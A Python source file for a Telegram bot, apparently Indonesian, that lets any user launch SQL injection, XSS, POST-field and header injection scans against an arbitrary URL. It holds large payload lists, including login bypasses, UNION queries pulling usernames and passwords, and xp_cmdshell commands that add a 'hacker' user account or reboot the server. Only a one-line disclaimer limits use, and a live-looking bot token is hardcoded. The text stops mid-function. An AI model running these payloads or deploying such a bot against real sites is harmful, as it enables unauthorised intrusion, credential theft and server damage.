import sqlite3
import requests
import asyncio
import json
from telegram import Update
from telegram.ext import Application, CommandHandler, ContextTypes, MessageHandler, filters
from urllib.parse import urljoin, urlparse
import re
import time
from bs4 import BeautifulSoup

# Konfigurasi Bot
BOT_TOKEN = "8058238937:AAFwj1cdYgiEgQwInFCybVSaoN3vb28a1Go"
ADMIN_CHAT_ID = 8228774213

# Setup database
def init_db():
    conn = sqlite3.connect('scans.db')
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS scan_results
                 (id INTEGER PRIMARY KEY AUTOINCREMENT,
                  target_url TEXT,
                  scan_type TEXT,
                  vulnerability TEXT,
                  payload TEXT,
                  severity TEXT,
                  user_id INTEGER,
                  timestamp DATETIME DEFAULT CURRENT_TIMESTAMP)''')
    
    c.execute('''CREATE TABLE IF NOT EXISTS reports
                 (id INTEGER PRIMARY KEY AUTOINCREMENT,
                  target_url TEXT,
                  total_vulnerabilities INTEGER,
                  report_data TEXT,
                  user_id INTEGER,
                  timestamp DATETIME DEFAULT CURRENT_TIMESTAMP)''')
    
    c.execute('''CREATE TABLE IF NOT EXISTS users
                 (user_id INTEGER PRIMARY KEY,
                  username TEXT,
                  first_name TEXT,
                  last_name TEXT,
                  is_admin BOOLEAN DEFAULT 0,
                  join_date DATETIME DEFAULT CURRENT_TIMESTAMP)''')
    conn.commit()
    conn.close()

async def notify_admin(message):
    """Kirim notifikasi ke admin"""
    try:
        application = Application.builder().token(BOT_TOKEN).build()
        await application.bot.send_message(
            chat_id=ADMIN_CHAT_ID,
            text=message,
            parse_mode='HTML'
        )
    except Exception as e:
        print(f"Error sending admin notification: {e}")

async def log_user_activity(update: Update, action: str):
    """Log aktivitas user ke database"""
    try:
        user = update.effective_user
        conn = sqlite3.connect('scans.db')
        c = conn.cursor()
        
        # Cek apakah user sudah ada
        c.execute('SELECT * FROM users WHERE user_id = ?', (user.id,))
        if not c.fetchone():
            # Tambah user baru
            c.execute('''INSERT INTO users 
                        (user_id, username, first_name, last_name, is_admin)
                        VALUES (?, ?, ?, ?, ?)''',
                     (user.id, user.username, user.first_name, user.last_name, user.id == ADMIN_CHAT_ID))
        
        conn.commit()
        conn.close()
        
        # Kirim notifikasi ke admin untuk user baru
        if user.id != ADMIN_CHAT_ID:
            await notify_admin(
                f"👤 <b>User Baru Bergabung</b>\n"
                f"ID: {user.id}\n"
                f"Username: @{user.username}\n"
                f"Nama: {user.first_name} {user.last_name or ''}\n"
                f"Aksi: {action}"
            )
    except Exception as e:
        print(f"Error logging user activity: {e}")

# COMPREHENSIVE SQL INJECTION PAYLOADS
SQLI_PAYLOADS = [
    # Basic Authentication Bypass
    "' OR '1'='1",
    "\" OR \"1\"=\"1",
    "' OR 1=1 --",
    "\" OR 1=1 --",
    "' OR 'x'='x",
    "\" OR \"x\"=\"x",
    "') OR ('x'='x",
    "\") OR (\"x\"=\"x",
    "OR 2>1",
    "' OR 1=1#",
    "\" OR 1=1#",
    "' OR '1'='1' --",
    "\" OR \"1\"=\"1\" --",
    "' OR 'x'='x' --",
    "\" OR \"x\"=\"x\" --",
    "admin' --",
    "admin\" --",
    "' OR 1=1;",
    "\" OR 1=1;",
    "' OR '1'='1'; --",
    "\" OR \"1\"=\"1\"; --",
    "' OR 'x'='x'; --",
    "\" OR \"x\"=\"x\"; --",
    
    # Union Based SQLi
    "' UNION ALL SELECT 1,NULL,'<script>alert(\"XSS\")</script>',table_name FROM information_schema.tables WHERE table_schema = 'public' --",
    "\" UNION ALL SELECT 1,NULL,'<script>alert(\"XSS\")</script>',table_name FROM information_schema.tables WHERE table_schema = 'public' --",
    "' UNION ALL SELECT username,password FROM users --",
    "\" UNION ALL SELECT username,password FROM users --",
    "' UNION ALL SELECT 1,2,3,4,5,6,7,8 --",
    "\" UNION ALL SELECT 1,2,3,4,5,6,7,8 --",
    "' UNION ALL SELECT NULL,username,password FROM users --",
    "\" UNION ALL SELECT NULL,username,password FROM users --",
    "' UNION ALL SELECT @@version --",
    "\" UNION ALL SELECT @@version --",
    "' UNION ALL SELECT version() --",
    "\" UNION ALL SELECT version() --",
    
    # Command Execution
    "'; EXEC xp_cmdshell('net user hacker hacker /add /comment:\"Hacker Account\"'); --",
    "\"; EXEC xp_cmdshell(\"net user hacker hacker /add /comment:\"Hacker Account\"\"); --",
    "'; EXEC master.dbo.xp_cmdshell 'net user hacker hacker /add /comment:\"Hacker Account\"' --",
    "\"; EXEC master.dbo.xp_cmdshell \"net user hacker hacker /add /comment:\"Hacker Account\"\" --",
    "'; shutdown -r -t 0 --",
    "\"; shutdown -r -t 0 --",
    
    # Time-Based Blind SQLi
    "'; WAITFOR DELAY '0:0:10' --",
    "\"; WAITFOR DELAY \"0:0:10\" --",
    "' AND sleep(10) --",
    "\" AND sleep(10) --",
    "' AND benchmark(10000000,MD5(\"test\")) --",
    "\" AND benchmark(10000000,MD5(\"test\")) --",
    "' AND (SELECT * FROM (SELECT(SLEEP(5)))a) --",
    "\" AND (SELECT * FROM (SELECT(SLEEP(5)))a) --",
    
    # Boolean-Based Blind SQLi
    "' AND 1=1 UNION ALL SELECT 1,2,3,4,5,6,7,8,9,10 --",
    "\" AND 1=1 UNION ALL SELECT 1,2,3,4,5,6,7,8,9,10 --",
    "' AND 0<>(SELECT count(*) FROM information_schema.tables WHERE table_schema=database()) --",
    "\" AND 0<>(SELECT count(*) FROM information_schema.tables WHERE table_schema=database()) --",
    
    # Advanced Techniques
    "' HAVING 1=1 --",
    "\" HAVING 1=1 --",
    "' GROUP BY column_name --",
    "\" GROUP BY column_name --",
    "' ORDER BY 1 --",
    "\" ORDER BY 1 --",
    "' LIMIT 1 --",
    "\" LIMIT 1 --",
    
    # Database Specific
    "' RLIKE (SELECT (CASE WHEN (1=1) THEN 0x41 ELSE 0x42 END)) --",
    "\" RLIKE (SELECT (CASE WHEN (1=1) THEN 0x41 ELSE 0x42 END)) --",
    "' LIKE '%admin%' --",
    "\" LIKE \"%admin%\" --",
    "' NOT LIKE '%admin%' --",
    "\" NOT LIKE \"%admin%\" --",
    "' SOUNDS LIKE 'admin' --",
    "\" SOUNDS LIKE \"admin\" --",
    "' REGEXP 'admin' --",
    "\" REGEXP \"admin\" --",
    "' NOT REGEXP 'admin' --",
    "\" NOT REGEXP \"admin\" --",
    
    # Subquery Techniques
    "' WHERE column_name IN (SELECT column_name FROM table_name) --",
    "\" WHERE column_name IN (SELECT column_name FROM table_name) --",
    "' WHERE column_name BETWEEN value1 AND value2 --",
    "\" WHERE column_name BETWEEN value1 AND value2 --",
    "' AND column_name IS NULL --",
    "\" AND column_name IS NULL --",
    "' AND column_name IS NOT NULL --",
    "\" AND column_name IS NOT NULL --",
    "' AND EXISTS (SELECT * FROM table_name) --",
    "\" AND EXISTS (SELECT * FROM table_name) --",
    
    # Version Detection
    "' AND SUBSTRING(@@version,1,1) = '5' --",
    "\" AND SUBSTRING(@@version,1,1) = \"5\" --",
    "' AND ORD(MID(@@version,1,1))>53 --",
    "\" AND ORD(MID(@@version,1,1))>53 --",
    
    # Privilege Escalation
    "' AND ((SELECT IS_SRVROLEMEMBER(''sysadmin''))=1) --",
    "\" AND ((SELECT IS_SRVROLEMEMBER(\"sysadmin\"))=1) --",
    "' AND (SELECT COUNT(*) FROM sys.sysobjects)>0 --",
    "\" AND (SELECT COUNT(*) FROM sys.sysobjects)>0 --",
    
    # Database Enumeration
    "' AND (SELECT TOP 1 name FROM sys.databases)=''master'' --",
    "\" AND (SELECT TOP 1 name FROM sys.databases)=\"\"master\"\" --",
    "' AND @@SERVERNAME=''YourServerName'' --",
    "\" AND @@SERVERNAME=\"\"YourServerName\"\" --",
    "' AND DB_NAME()=''YourDatabaseName'' --",
    "\" AND DB_NAME()=\"\"YourDatabaseName\"\" --",
    
    # User Enumeration
    "' AND USER_NAME()=''dbo'' --",
    "\" AND USER_NAME()=\"\"dbo\"\" --",
    "' AND SYSTEM_USER=''sa'' --",
    "\" AND SYSTEM_USER=\"\"sa\"\" --",
    "' AND SESSION_USER=''dbo'' --",
    "\" AND SESSION_USER=\"\"dbo\"\" --",
    "' AND CURRENT_USER=''dbo'' --",
    "\" AND CURRENT_USER=\"\"dbo\"\" --",
    
    # System Information
    "' AND ORIGINAL_LOGIN()=''sa'' --",
    "\" AND ORIGINAL_LOGIN()=\"\"sa\"\" --",
    "' AND APP_NAME()=''Microsoft SQL Server Management Studio'' --",
    "\" AND APP_NAME()=\"\"Microsoft SQL Server Management Studio\"\" --",
    "' AND SUSER_SNAME()=''sa'' --",
    "\" AND SUSER_SNAME()=\"\"sa\"\" --",
    
    # Permission Checks
    "' AND IS_MEMBER(''db_owner'')=1 --",
    "\" AND IS_MEMBER(\"\"db_owner\"\")=1 --",
    "' AND HAS_PERMS_BY_NAME(''YourTableName'', ''OBJECT'', ''SELECT'')=1 --",
    "\" AND HAS_PERMS_BY_NAME(\"\"YourTableName\"\", \"\"OBJECT\"\", \"\"SELECT\"\")=1 --",
    
    # File System Access
    "' AND FILE EXISTS (''C:\\boot.ini'') --",
    "\" AND FILE EXISTS (\"C:\\boot.ini\") --",
    
    # Password Policy
    "' AND IS_DISABLED=0 --",
    "\" AND IS_DISABLED=0 --",
    "' AND PASSWORD IS NOT NULL --",
    "\" AND PASSWORD IS NOT NULL --",
    "' AND IS_ACCOUNT_LOCKED=0 --",
    "\" AND IS_ACCOUNT_LOCKED=0 --",
    
    # Advanced System Queries
    "' AND MUST_CHANGE_PASSWORD=0 --",
    "\" AND MUST_CHANGE_PASSWORD=0 --",
    "' AND AUTHENTICATION_TYPE=''WINDOWS'' --",
    "\" AND AUTHENTICATION_TYPE=\"\"WINDOWS\"\" --",
    "' AND IS_POLICY_CHECKED=1 --",
    "\" AND IS_POLICY_CHECKED=1 --",
    
    # Cryptographic Functions
    "' AND CRC32(''test'') > 0 --",
    "\" AND CRC32(\"test\") > 0 --",
    "' AND MD5(''test'') = ''098f6bcd4621d373cade4e832627b4f6'' --",
    "\" AND MD5(\"test\") = \"098f6bcd4621d373cade4e832627b4f6\" --",
    "' AND SHA1(''test'') = ''a94a8fe5ccb19ba61c4c0873d391e987982fbbd3'' --",
    "\" AND SHA1(\"test\") = \"a94a8fe5ccb19ba61c4c0873d391e987982fbbd3\" --",
    
    # String Functions
    "' AND CONCAT(''te'', ''st'') = ''test'' --",
    "\" AND CONCAT(\"te\", \"st\") = \"test\" --",
    "' AND LENGTH(''test'') = 4 --",
    "\" AND LENGTH(\"test\") = 4 --",
    "' AND LOWER(''TEST'') = ''test'' --",
    "\" AND LOWER(\"TEST\") = \"test\" --",
    "' AND UPPER(''test'') = ''TEST'' --",
    "\" AND UPPER(\"test\") = \"TEST\" --",
    
    # Mathematical Functions
    "' AND ABS(-1) = 1 --",
    "\" AND ABS(-1) = 1 --",
    "' AND CEILING(1.5) = 2 --",
    "\" AND CEILING(1.5) = 2 --",
    "' AND FLOOR(1.5) = 1 --",
    "\" AND FLOOR(1.5) = 1 --",
    "' AND ROUND(1.5) = 2 --",
    "\" AND ROUND(1.5) = 2 --",
    
    # Complex Union Patterns
    "' UNION ALL SELECT NULL,NULL,CONCAT(0x7176767a71,(SELECT (ELT(4047=4047,1))),0x71716b7871),NULL,NULL,NULL,NULL#",
    "\" UNION ALL SELECT NULL,NULL,CONCAT(0x7176767a71,(SELECT (ELT(4047=4047,1))),0x71716b7871),NULL,NULL,NULL,NULL#",
    "' UNION ALL SELECT CONCAT(0x7176767a71,(SELECT (ELT(4047=4047,1))),0x71716b7871)#",
    "\" UNION ALL SELECT CONCAT(0x7176767a71,(SELECT (ELT(4047=4047,1))),0x71716b7871)#",
    
    # Advanced Blind SQLi
    "' HAVING 1=1 PROCEDURE ANALYSE(extractvalue(rand(),concat(0x3a,(select (version())))),1)#",
    "\" HAVING 1=1 PROCEDURE ANALYSE(extractvalue(rand(),concat(0x3a,(select (version())))),1)#",
    "' HAVING 1=1 AND 1=RAND(0)*(SELECT 0 FROM (SELECT(SLEEP(5)))_)#",
    "\" HAVING 1=1 AND 1=RAND(0)*(SELECT 0 FROM (SELECT(SLEEP(5)))_)#",
    
    # Benchmark Attacks
    "' AND BENCHMARK(5000000,ENCODE(''kSqYmJbqb'', ''DuOMvKjztn''))#",
    "\" AND BENCHMARK(5000000,ENCODE(\"kSqYmJbqb\", \"DuOMvKjztn\"))#",
    
    # Complex Conditional Queries
    "' AND GT(ORD(MID((SELECT IFNULL(CAST(USERNAME AS CHAR),0x20)FROM INFORMATION_SCHEMA.COLUMNS WHERE TABLE_NAME=0x61646D696E204C494D49542031),1,1)),75)#",
    "\" AND GT(ORD(MID((SELECT IFNULL(CAST(USERNAME AS CHAR),0x20)FROM INFORMATION_SCHEMA.COLUMNS WHERE TABLE_NAME=0x61646D696E204C494D49542031),1,1)),75)#",
    
    # Table Existence Checks
    "' AND (SELECT COUNT(*) FROM users) > 0#",
    "\" AND (SELECT COUNT(*) FROM users) > 0#",
    "' AND (SELECT COUNT(*) FROM users WHERE username LIKE ''admin%'') > 0#",
    "\" AND (SELECT COUNT(*) FROM users WHERE username LIKE \"admin%\") > 0#",
    "' AND (SELECT COUNT(*) FROM users WHERE username = ''admin'') > 0#",
    "\" AND (SELECT COUNT(*) FROM users WHERE username = \"admin\") > 0#",
    "' AND EXISTS (SELECT * FROM users)#",
    "\" AND EXISTS (SELECT * FROM users)#"
]

# XSS Payloads (Extended)
XSS_PAYLOADS = [
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert('XSS')>",
    "<svg onload=alert('XSS')>",
    "\"><script>alert('XSS')</script>",
    "javascript:alert('XSS')",
    "<body onload=alert('XSS')>",
    "<ScRiPt>alert('XSS')</ScRiPt>",
    "<img src=x oneRrOr=alert('XSS')>",
    "javascript:alert(String.fromCharCode(88,83,83))",
    "#<script>alert('XSS')</script>",
    "?param=<script>alert('XSS')</script>",
    "<iframe src=\"javascript:alert('XSS')\">",
    "<object data=\"javascript:alert('XSS')\">",
    "<embed src=\"javascript:alert('XSS')\">",
    "<video><source onerror=\"alert('XSS')\">",
    "<audio><source onerror=\"alert('XSS')\">",
    "<form><button formaction=\"javascript:alert('XSS')\">",
    "<math><mi//xlink:href=\"data:x,<script>alert('XSS')</script>\">",
    "<link rel=import href=\"javascript:alert('XSS')\">"
]

# Header Injection Payloads
HEADER_PAYLOADS = {
    'User-Agent': SQLI_PAYLOADS[:10] + XSS_PAYLOADS[:5],
    'Referer': SQLI_PAYLOADS[:10] + XSS_PAYLOADS[:5],
    'Cookie': SQLI_PAYLOADS[:15],
    'X-Forwarded-For': ['127.0.0.1', 'localhost'] + SQLI_PAYLOADS[:5],
    'X-Real-IP': ['127.0.0.1', '192.168.1.1'] + SQLI_PAYLOADS[:5],
    'X-Client-IP': ['127.0.0.1'] + SQLI_PAYLOADS[:3]
}

# POST Parameter Testing
POST_PAYLOADS = {
    'username': SQLI_PAYLOADS[:20],
    'password': SQLI_PAYLOADS[:20],
    'email': SQLI_PAYLOADS[:15] + XSS_PAYLOADS[:5],
    'search': SQLI_PAYLOADS[:10] + XSS_PAYLOADS[:10],
    'query': SQLI_PAYLOADS[:10] + XSS_PAYLOADS[:10],
    'id': SQLI_PAYLOADS[:15],
    'user': SQLI_PAYLOADS[:15],
    'login': SQLI_PAYLOADS[:20],
    'admin': SQLI_PAYLOADS[:15]
}

def save_scan_result(target, scan_type, vulnerability, payload, severity, user_id):
    conn = sqlite3.connect('scans.db')
    c = conn.cursor()
    c.execute('''INSERT INTO scan_results 
                 (target_url, scan_type, vulnerability, payload, severity, user_id) 
                 VALUES (?, ?, ?, ?, ?, ?)''',
              (target, scan_type, vulnerability, payload, severity, user_id))
    conn.commit()
    conn.close()

def save_report(target, total_vulns, report_data, user_id):
    conn = sqlite3.connect('scans.db')
    c = conn.cursor()
    c.execute('''INSERT INTO reports 
                 (target_url, total_vulnerabilities, report_data, user_id) 
                 VALUES (?, ?, ?, ?)''',
              (target, total_vulns, json.dumps(report_data), user_id))
    conn.commit()
    conn.close()

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await log_user_activity(update, "start")
    
    user = update.effective_user
    is_admin = user.id == ADMIN_CHAT_ID
    
    welcome_text = (
        f"🛡️ **Advanced SQLi & XSS Scanner**\n\n"
        f"Halo {user.first_name}! 👋\n"
    )
    
    if is_admin:
        welcome_text += "👑 **Status: Admin**\n\n"
    else:
        welcome_text += "👤 **Status: User**\n\n"
    
    welcome_text += (
        "**Perintah yang tersedia:**\n"
        "/sqli <url> - Scan SQL Injection\n"
        "/xss <url> - Scan XSS vulnerabilities\n"
        "/post_scan <url> - Test POST parameters\n"
        "/header_scan <url> - Test header injections\n"
        "/full_scan <url> - Comprehensive security scan\n"
        "/generate_report <url> - Generate detailed report\n"
        "/payloads - Show available payload categories\n"
        "/history - Lihat hasil scan\n"
        "/stats - Lihat statistik bot\n"
    )
    
    if is_admin:
        welcome_text += "/admin_stats - Statistik admin\n/clear - Hapus history\n"
    
    welcome_text += f"\n📊 **Payload Stats:**\n"
    welcome_text += f"• SQLi Payloads: {len(SQLI_PAYLOADS)}\n"
    welcome_text += f"• XSS Payloads: {len(XSS_PAYLOADS)}\n"
    welcome_text += f"• Header Payloads: {sum(len(v) for v in HEADER_PAYLOADS.values())}\n\n"
    welcome_text += "⚠️ **Hanya untuk testing authorized systems!**"
    
    await update.message.reply_text(welcome_text)

async def payloads_info(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await log_user_activity(update, "payloads_info")
    
    payload_categories = {
        "SQL Injection": [
            "Basic Authentication Bypass",
            "Union Based Attacks", 
            "Time-Based Blind SQLi",
            "Boolean-Based Blind SQLi",
            "Error-Based SQLi",
            "Command Execution",
            "Database Enumeration",
            "Privilege Escalation",
            "File System Access"
        ],
        "XSS": [
            "Reflected XSS",
            "Stored XSS", 
            "DOM-Based XSS",
            "Filter Evasion",
            "Event Handlers"
        ],
        "Header Injection": [
            "User-Agent Injection",
            "Referer Header Manipulation",
            "Cookie Injection",
            "IP Spoofing"
        ]
    }
    
    text = "📋 **Available Payload Categories:**\n\n"
    for category, techniques in payload_categories.items():
        text += f"🔸 **{category}:**\n"
        for technique in techniques:
            text += f"   • {technique}\n"
        text += "\n"
    
    text += f"📊 **Total Payloads:** {len(SQLI_PAYLOADS) + len(XSS_PAYLOADS) + sum(len(v) for v in HEADER_PAYLOADS.values())}"
    
    await update.message.reply_text(text)

async def advanced_sqli_scan(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await log_user_activity(update, "sqli_scan")
    
    if not context.args:
        await update.message.reply_text("❌ Format: /sqli <url>")
        return
    
    target_url = context.args[0]
    user_id = update.effective_user.id
    
    progress_msg = await update.message.reply_text(f"🔍 Starting advanced SQLi scan on: {target_url}\n📊 Testing {len(SQLI_PAYLOADS)} payloads...")
    
    vulnerabilities_found = []
    tested_payloads = 0
    
    # Test in batches to show progress
    batch_size = 50
    total_batches = (len(SQLI_PAYLOADS) + batch_size - 1) // batch_size
    
    for batch_num in range(total_batches):
        start_idx = batch_num * batch_size
        end_idx = min(start_idx + batch_size, len(SQLI_PAYLOADS))
        batch_payloads = SQLI_PAYLOADS[start_idx:end_idx]
        
        await progress_msg.edit_text(
            f"🔍 Scanning: {target_url}\n"
            f"📊 Progress: {end_idx}/{len(SQLI_PAYLOADS)} payloads\n"
            f"🚨 Vulnerabilities found: {len(vulnerabilities_found)}"
        )
        
        for payload in batch_payloads:
            try:
                tested_payloads += 1
                
                # Test GET parameters
                test_params = {
                    'id': payload, 'search': payload, 'user': payload, 
                    'category': payload, 'product': payload, 'page': payload
                }
                
                response = requests.get(target_url, params=test_params, timeout=10, verify=False)
                
                # Comprehensive SQL error patterns
                error_patterns = [
                    r"mysql_fetch_array",
                    r"ORA-[0-9]",
                    r"Microsoft OLE DB Provider",
                    r"SQL syntax",
                    r"Warning: mysql",
                    r"PostgreSQL.*ERROR",
                    r"SQLite3.*Error",
                    r"Unclosed quotation mark",
                    r"you have an error in your sql syntax",
                    r"Microsoft SQL Server",
                    r"MySQL server version",
                    r"PostgreSQL.*query",
                    r"SQLite/JDBCDriver",
                    r"System.Data.SQLite",
                    r"SQLite.Exception",
                    r"Warning.*pg_",
                    r"Warning.*oci",
                    r"Warning.*mssql_",
                    r"Driver.*SQL",
                    r"Syntax error.*SQL",
                    r"Unexpected end of command in SQL statement",
                    r"org.hibernate.exception.SQLGrammarException",
                    r"java.sql.SQLException",
                    r"Microsoft OLE DB Provider for SQL Server",
                    r"Error.*SQL",
                    r"Invalid SQL statement",
                    r"SQL command not properly ended",
                    r"PLS-[0-9]",
                    r"DB2 SQL Error"
                ]
                
                for pattern in error_patterns:
                    if re.search(pattern, response.text, re.IGNORECASE):
                        vulnerability_type = "SQL Injection"
                        if "time" in payload.lower() or "sleep" in payload.lower() or "waitfor" in payload.lower():
                            vulnerability_type = "Time-Based Blind SQL Injection"
                        elif "union" in payload.lower():
                            vulnerability_type = "Union-Based SQL Injection"
                        elif "benchmark" in payload.lower():
                            vulnerability_type = "Benchmark-Based SQL Injection"
                        
                        vulnerabilities_found.append({
                            'type': vulnerability_type,
                            'payload': payload[:100] + "..." if len(payload) > 100 else payload,
                            'severity': 'HIGH',
                            'method': 'GET'
                        })
                        save_scan_result(target_url, 'SQLi', vulnerability_type, payload, 'HIGH', user_id)
                        break
                        
            except Exception as e:
                continue
        
        # Small delay between batches
        await asyncio.sleep(1)
    
    # Generate results
    if vulnerabilities_found:
        result_text = f"🚨 **SQL Injection Scan Complete**\n\n"
        result_text += f"**Target:** {target_url}\n"
        result_text += f"**Payloads Tested:** {tested_payloads}\n"
        result_text += f"**Vulnerabilities Found:** {len(vulnerabilities_found)}\n\n"
        
        # Group by vulnerability type
        vuln_types = {}
        for vuln in vulnerabilities_found:
            vuln_type = vuln['type']
            if vuln_type not in vuln_types:
                vuln_types[vuln_type] = []
            vuln_types[vuln_type].append(vuln)
        
        for vuln_type, vulns in vuln_types.items():
            result_text += f"**{vuln_type}:** {len(vulns)} instances\n"
        
        result_text += "\n**Top Vulnerabilities:**\n"
        for i, vuln in enumerate(vulnerabilities_found[:10]):
            result_text += f"\n{i+1}. **{vuln['type']}**\n"
            result_text += f"   Payload: `{vuln['payload']}`\n"
            result_text += f"   Severity: {vuln['severity']}\n"
        
        if len(vulnerabilities_found) > 10:
            result_text += f"\n... and {len(vulnerabilities_found) - 10} more vulnerabilities"
            
        # Notify admin about critical findings
        if user_id != ADMIN_CHAT_ID and len(vulnerabilities_found) > 0:
            await notify_admin(
                f"🚨 <b>Vulnerabilities Found by User</b>\n"
                f"User ID: {user_id}\n"
                f"Target: {target_url}\n"
                f"Vulnerabilities: {len(vulnerabilities_found)}\n"
                f"Scan Type: SQL Injection"
            )
            
    else:
        result_text = f"✅ **SQL Injection Scan Complete**\n\n"
        result_text += f"**Target:** {target_url}\n"
        result_text += f"**Payloads Tested:** {tested_payloads}\n"
        result_text += f"**Vulnerabilities Found:** 0\n\n"
        result_text += "No SQL Injection vulnerabilities detected with the current payload set."
    
    await progress_msg.edit_text(result_text)

async def sqli_scan(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await advanced_sqli_scan(update, context)

async def xss_scan(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await log_user_activity(update, "xss_scan")
    
    if not context.args:
        await update.message.reply_text("❌ Format: /xss <url>")
        return
    
    target_url = context.args[0]
    user_id = update.effective_user.id
    
    await update.message.reply_text(f"🔍 Memulai XSS scan pada: {target_url}")
    
    vulnerabilities_found = []
    
    for payload in XSS_PAYLOADS:
        try:
            # Test GET parameters
            test_params = {'q': payload, 'search': payload, 'input': payload, 'name': payload}
            response = requests.get(target_url, params=test_params, timeout=10)
            
            # Check if payload is reflected without encoding
            if payload in response.text:
                # Check if script tags are intact
                soup = BeautifulSoup(response.text, 'html.parser')
                scripts = soup.find_all('script')
                
                for script in scripts:
                    if payload in str(script):
                        vulnerabilities_found.append({
                            'type': 'Reflected XSS',
                            'payload': payload,
                            'severity': 'HIGH',
                            'method': 'GET'
                        })
                        save_scan_result(target_url, 'XSS', 'Reflected XSS', payload, 'HIGH', user_id)
                        break
                
        except Exception as e:
            continue
    
    if vulnerabilities_found:
        result_text = "🚨 **XSS Vulnerabilities Found:**\n\n"
        for vuln in vulnerabilities_found[:5]:
            result_text += f"**Type:** {vuln['type']}\n"
            result_text += f"**Payload:** `{vuln['payload']}`\n"
            result_text += f"**Method:** {vuln['method']}\n"
            result_text += f"**Severity:** {vuln['severity']}\n\n"
    else:
        result_text = "✅ No XSS vulnerabilities detected"
    
    await update.message.reply_text(result_text)

async def post_scan(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await log_user_activity(update, "post_scan")
    
    if not context.args:
        await update.message.reply_text("❌ Format: /post_scan <url>")
        return
    
    target_url = context.args[0]
    user_id = update.effective_user.id
    
    await update.message.reply_text(f"🔍 Testing POST parameters pada: {target_url}")
    
    vulnerabilities_found = []
    
    # Test common POST endpoints
    endpoints = ['/login', '/admin', '/search', '/contact', '/register']
    
    for endpoint in endpoints:
        full_url = urljoin(target_url, endpoint)
        
        for field, payloads in POST_PAYLOADS.items():
            for payload in payloads:
                try:
                    data = {field: payload}
                    response = requests.post(full_url, data=data, timeout=10, allow_redirects=False)
                    
                    # Check for SQL errors
                    error_patterns = [
                        r"mysql_fetch_array",
                        r"SQL syntax",
                        r"Warning: mysql"
                    ]
                    
                    for pattern in error_patterns:
                        if re.search(pattern, response.text, re.IGNORECASE):
                            vulnerabilities_found.append({
                                'type': 'SQL Injection (POST)',
                                'endpoint': endpoint,
                                'field': field,
                                'payload': payload,
                                'severity': 'HIGH'
                            })
                            save_scan_result(target_url, 'POST_SQLi', f'SQL Injection in {field}', payload, 'HIGH', user_id)
                            break
                    
                    # Check for XSS
                    if payload in response.text and any(tag in payload for tag in ['<script>', 'onerror', 'onload']):
                        vulnerabilities_found.append({
                            'type': 'XSS (POST)',
                            'endpoint': endpoint,
                            'field': field,
                            'payload': payload,
                            'severity': 'HIGH'
                        })
                        save_scan_result(target_url, 'POST_XSS', f'XSS in {field}', payload, 'HIGH', user_id)
                            
                except Exception as e:
                    continue
    
    if vulnerabilities_found:
        result_text = "🚨 **POST Parameter Vulnerabilities Found:**\n\n"
        for vuln in vulnerabilities_found[:5]:
            result_text += f"**Type:** {vuln['type']}\n"
            result_text += f"**Endpoint:** {vuln['endpoint']}\n"
            result_text += f"**Field:** {vuln['field']}\n"
            result_text += f"**Payload:** `{vuln['payload']}`\n"
            result_text += f"**Severity:** {vuln['severity']}\n\n"
    else:
        result_text = "✅ No POST parameter vulnerabilities detected"
    
    await update.message.reply_text(result_text)

async def header_scan(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await log_user_activity(update, "header_scan")
    
    if not context.args:
        await update.message.reply_text("❌ Format: /header_scan <url>")
        return
    
    target_url = context.args[0]
    user_id = update.effective_user.id
    
    await update.message.reply_text(f"🔍 Testing header injections pada: {target_url}")
    
    vulnerabilities_found = []
    
    for header, payloads in HEADER_PAYLOADS.items():
        for payload in payloads:
            try:
                headers = {header: payload}
                response = requests.get(target_url, headers=headers, timeout=10)
                
                # Check if header value is reflected
                if payload in response.text:
                    vulnerabilities_found.append({
                        'type': 'Header Injection',
                        'header': header,
                        'payload': payload,
                        'severity': 'MEDIUM'
                    })
                    save_scan_result(target_url, 'HEADER', f'Header Injection in {header}', payload, 'MEDIUM', user_id)
                    
            except Exception as e:
                continue
    
    if vulnerabilities_found:
        result_text = "🚨 **Header Injection Vulnerabilities Found:**\n\n"
        for vuln in vulnerabilities_found[:5]:
            result_text += f"**Type:** {vuln['type']}\n"
            result_text += f"**Header:** {vuln['header']}\n"
            result_text += f"**Payload:** `{vuln['payload']}`\n"
            result_text += f"**Severity:** {vuln['severity']}\n\n"
    else:
        result_text = "✅ No header injection vulnerabilities detected"
    
    await update.message.reply_text(result_text)

async def full_scan(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await log_user_activity(update, "full_scan")
    
    if not context.args:
        await update.message.reply_text("❌ Format: /full_scan <url>")
        return
    
    target_url = context.args[0]
    user_id = update.effective_user.id
    
    progress_msg = await update.message.reply_text("🔄 Starting comprehensive security scan...")
    
    # Run all scans sequentially
    scans = [
        ("SQL Injection", sqli_scan),
        ("XSS", xss_scan),
        ("POST Parameters", post_scan),
        ("Header Injection", header_scan)
    ]
    
    total_vulnerabilities = 0
    
    for scan_name, scan_func in scans:
        await progress_msg.edit_text(f"🔍 Running {scan_name} scan...")
        
        # Create temporary update object for the scan function
        class TempUpdate:
            def __init__(self, update):
                self.effective_user = update.effective_user
                self.effective_chat = update.effective_chat
                self.message = update.message
                
        temp_update = TempUpdate(update)
        
        # Run the scan
        await scan_func(temp_update, context)
        await asyncio.sleep(2)
    
    await progress_msg.edit_text("✅ Comprehensive scan completed!")

async def generate_report(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await log_user_activity(update, "generate_report")
    
    if not context.args:
        await update.message.reply_text("❌ Format: /generate_report <url>")
        return
    
    target_url = context.args[0]
    user_id = update.effective_user.id
    
    # Get vulnerabilities from database
    conn = sqlite3.connect('scans.db')
    c = conn.cursor()
    c.execute('''SELECT * FROM scan_results WHERE target_url = ? AND user_id = ? ORDER BY timestamp DESC''', (target_url, user_id))
    results = c.fetchall()
    conn.close()
    
    if not results:
        await update.message.reply_text("📝 No scan data found for this URL")
        return
    
    # Generate report
    report_data = {
        'target': target_url,
        'scan_date': time.strftime('%Y-%m-%d %H:%M:%S'),
        'total_vulnerabilities': len(results),
        'vulnerabilities': []
    }
    
    high_count = medium_count = low_count = 0
    
    for result in results:
        vuln = {
            'type': result[2],
            'vulnerability': result[3],
            'payload': result[4],
            'severity': result[5],
            'timestamp': result[7]
        }
